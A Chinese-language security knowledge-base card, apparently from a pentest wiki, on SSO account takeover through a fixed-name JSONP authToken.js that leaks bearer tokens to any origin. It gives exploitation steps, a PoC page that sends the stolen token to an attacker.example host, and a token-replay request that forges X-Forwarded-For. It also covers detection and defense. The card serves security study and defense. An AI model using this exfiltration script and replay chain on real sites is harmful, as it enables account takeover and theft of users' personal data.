---
id: web-generic-auth-sso-jsonp-authtoken-leak-account-takeover
title: SSO IdP 固定名 JSONP authToken.js 向任意源泄露认证 token：跨站重放 token 到各 RP 的 xdm-auth 接口换取会话 Cookie 接管账户
type: scenario
domain: web
path: web/generic/auth
technique: sso-jsonp-auth-token-leak-account-takeover
tags:
- jsonp
- sso
- auth-token
- cross-origin
- account-takeover
- credential-leak
- cookie
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V982
  verified_at: '2026-11-20T23:52:01+08:00'
  notes: 复核修复：原理首条已正确区分IdP与RP的Cookie归属——ccid属id.kolesa.kz（IdP域），各RP在token交换后分别持有kolesa.kz→ssid、market.kz→mtsid、krisha.kz→krssid，与原文图4映射一致，原问题已消除；其余原理、触发条件、PoC（authToken.js取token、xdm-auth 302 Set-Cookie、X-Forwarded-For伪造、重试30次）仍与原文及10张图一致；未复现PoC
url: /docs/web/generic/auth/web-generic-auth-sso-jsonp-authtoken-leak-account-takeover/
draft: false
kb_aliases:
- 不安全 JSONP 绕过 SSO
- SSO JSONP 账户接管
- authToken.js token 泄露
- xdm-auth token 交换
- JSONP SSO 单点登录接管
- is_authenticated token 泄露
---

## 一句话结论

当 SSO 身份提供方（IdP）把当前会话的认证 token 以固定名 JSONP/JS 端点（如 `https://id.example.com/authToken.js` 返回 `window.xdm={sess:{is_authenticated:1,token:'...'}}`）发布，且不校验来源时，任意站点都能用 `<script src>` 加载它并读出受害者 token（script 不受同源策略限制）；攻击者再用该 token 请求各业务站点（RP）的 token 交换接口（如 `/user/ajax-xdm-auth/?token=...`）换取对应站点的会话 Cookie，即可在不知道密码的情况下接管受害者在所有接入 SSO 的站点上的账户。

## 原理

- **SSO 的凭证分布**：典型 SSO 中 IdP（如 `id.example.com`，文中 `id.kolesa.kz`）保存登录态 Cookie（文中为 `ccid`），各 RP（文中 kolesa.kz/market.kz/krisha.kz）在 token 交换后各自持有本站会话 Cookie（分别为 `ssid`/`mtsid`/`krssid`），跨域传参依赖 IdP 签发的认证 token——一个 bearer 凭证。
- **JSONP/script 跨域读取**：浏览器对 `<script src>` 不施加同源策略。RP 为了避免配置 CORS，用 JSONP 向 IdP 取 token：页面里存在 `<script src="https://id.example.com/authToken.js">`，该 JS 把 token 赋给全局对象 `window.xdm`。由于脚本在**引用页面**上下文中执行，IdP 的响应内容对任何引用它的页面都是可读的——谁引用谁就能拿到 token。
- **为什么等于绕过 SSO**：SSO 的安全假设是“只有受信任的 RP 能拿到 token”。固定名 JSONP 端点没有 Origin/Referer 白名单，也没有把 token 绑定到发起方，实际上把 token 公开给了任意 origin；token 又是可跨站重放的 bearer 凭证，攻击者拿到即可代替用户完成 token→会话的交换。
- **token 交换接口**：RP 的 `/user/ajax-xdm-auth/?token=<token>` 校验 token 后返回 302 并 `Set-Cookie` 本站会话（`ssid`/`mtsid`/`krssid`）。交换发生在攻击者服务器而非受害者浏览器，因此不受浏览器 Cookie 域限制；若交换端按 IP 校验，攻击者用 `X-Forwarded-For: <victim_ip>` 伪造（原文利用代码即如此）。
- **利用为何只需一次点击**：受害者只要登录过任一 SSO 站点，访问恶意页面时 script 请求会自动带上 IdP 域下的登录 Cookie，返回 `is_authenticated:1` 与 token；攻击页读出 token 外带，服务器完成交换与抓取。token 可能短时刷新/失效，原文客户端最多重试 30 次抓取新 token。
- **边界**：现代浏览器默认 `SameSite=Lax` 与第三方 Cookie 阻断会使跨站 script 请求不带 IdP Cookie，从而拿到未登录响应；IdP 校验 Origin/Referer、把 token 绑定到客户端（PKCE 式）、设置短时效/一次性、RP 校验交换来源 IP 且不信任 XFF 时均会削弱该链。原文测试环境 Cookie 属性能随跨站子资源发送。

## 触发条件

- 目标采用 SSO：一个 IdP + 多个 RP，RP 通过 JSONP/JS 向 IdP 获取当前用户的认证 token。
- IdP 的 token 端点可被任意 origin 以 script 加载，无 Origin/Referer 白名单、无调用方绑定（固定全局变量或固定回调名）。
- RP 提供 token 交换接口，接受 token 参数并下发本站会话 Cookie；token 在该接口可重放。
- 受害者已登录任一 SSO 站点，且 IdP Cookie 能随跨站 script 请求发送（`SameSite=None` 或旧版浏览器）。
- 攻击者可把恶意页面投递给受害者，并有可外带/中转的服务器；如需 IP 校验绕过，交换端信任 `X-Forwarded-For` 等头。

## 利用步骤

1. 识别 SSO 架构：多个业务站点共用同一登录跳转（IdP 域名），页面源码中出现指向 IdP 的 `authToken.js`/`xdm` 类 script。
2. 确认 token 端点无来源校验：在任意第三方 origin（或本地攻击页）用 `<script src="https://id.example.com/authToken.js">` 加载，登录状态下检查 `window.xdm.sess.is_authenticated` 与 `token` 是否可读。
3. 抓取 RP 的 token 交换流程：在浏览器网络面板找到 `/user/ajax-xdm-auth/?token=...`，确认 302 响应带 `Set-Cookie` 本站会话；记录各 RP 的 Cookie 名与会话后可访问的个人中心路径。
4. 搭建恶意页面：script 加载 IdP token 端点，onload 读取 `xdm.sess.token` 并 XHR 发往攻击者服务器；token 失效时重新加载并重试。
5. 服务端收到 token 后，逐个请求各 RP 的 `/user/ajax-xdm-auth/?token=<urlencode(token)>`；如交换端校验 IP，加 `X-Forwarded-For: <受害者IP>`（受害者 IP 可由攻击请求的 `REMOTE_ADDR` 取得）。
6. 从 302 Set-Cookie 提取 `ssid`/`mtsid`/`krssid`，带 Cookie 访问个人中心/设置页，解析用户信息与手机号等敏感数据，验证账户接管。
7. 仅在授权范围测试；完成后删除外带数据，通知厂商轮换 token/会话。

## PoC

攻击页（最小化）：

```html
<script>
function grabToken(){
  var s = document.createElement('script');
  s.src = 'https://id.example.com/authToken.js';   // 固定名 JSONP，任意源可加载
  s.onload = function(){
    if (window.xdm && xdm.sess && xdm.sess.is_authenticated == 1) {
      new Image().src = 'https://attacker.example/collect?token='
        + encodeURIComponent(xdm.sess.token);       // 外带受害者的 SSO token
    } else {
      setTimeout(grabToken, 1000);                  // 未登录/token 失效时重试
    }
  };
  document.head.appendChild(s);
}
grabToken();
</script>
```

服务端交换 token 换会话：

```http
GET /user/ajax-xdm-auth/?token=<stolen_token> HTTP/1.1
Host: site-a.example
X-Forwarded-For: <victim_ip>

HTTP/1.1 302 Found
Location: /user/ajax-xdm-auth/?dontSkipRedirect=1&tw=1
Set-Cookie: ssid=<session>; path=/
```

取得 Cookie 后访问 `/my/` 等个人页面即可读取受害者资料；其余 RP 用同一 token 重复交换。

## 变体与关联

- **与通用 JSONP 劫持的区别**：[[web-generic-jsonp-hijack-script-credential-read-token-theft]] 是攻击者自定义 callback 读取单个站点的会话数据/CSRF token；本卡是固定名全局对象（`window.xdm`）泄露 **SSO bearer token**，再跨多个 RP 兑换会话，触发面与危害范围不同。
- **SSO 票据劫持**：[[web-generic-auth-cas-service-open-redirect-ticket-theft-ato]]（CAS service 开放重定向窃取 ticket）是同一类“SSO 凭证在跨域传递中泄露”的另一条路径。
- **跨域读响应**：若 IdP 改为 CORS，错误的反射 Origin + `Allow-Credentials: true` 可达到同样效果，见 [[web-generic-cors-reflect-origin-credentials-read]]。
- **token 交换/签发类问题**：[[web-generic-auth-gettokenbyid-userid-token-issuance]]（token 按可控用户 id 签发）说明 bearer token 一旦签发即等同于身份。
- **变体**：token 也可能出现在 `callback` 可控的 JSONP、postMessage、Referer、URL 参数中；同一利用思路是先拿到 IdP 的 token，再按各 RP 的兑换方式换会话。

## 检测与防御

- **检测**：IdP 的 `authToken.js` 类端点出现跨站 Referer/无 Referer 的加载；token 交换接口在短时间内从与签发时不同的 IP/ASN 兑换（尤其 `X-Forwarded-For` 与真实来源不符）；同一 token 被多个 RP 连续兑换；新会话立即访问 `/my/`、设置页等敏感页面并批量拉取手机号/资料。
- **防御**：不要用 JSONP 传递任何会话 token；IdP 端点校验 Origin/Referer 白名单并对 token 做调用方绑定（OAuth/OIDC 授权码 + PKCE、一次性短时效 token）；RP 的 token 交换接口校验来源且不信任可伪造的 XFF，token 一次性使用；IdP 响应加 `Cross-Origin-Resource-Policy: same-origin` 阻止跨源 script 读取（或改用带凭证校验的 CORS）；Cookie 设 `HttpOnly; SameSite` 并缩短有效期；敏感资料接口加二次认证。
- **应急**：发现 token 泄露后立即失效相关会话与 token、强制重新登录；审计 IdP 与各 RP 的 token 兑换日志（IP/UA/时间）和异常个人资料读取；排查攻击页域名与 Referer 来源。
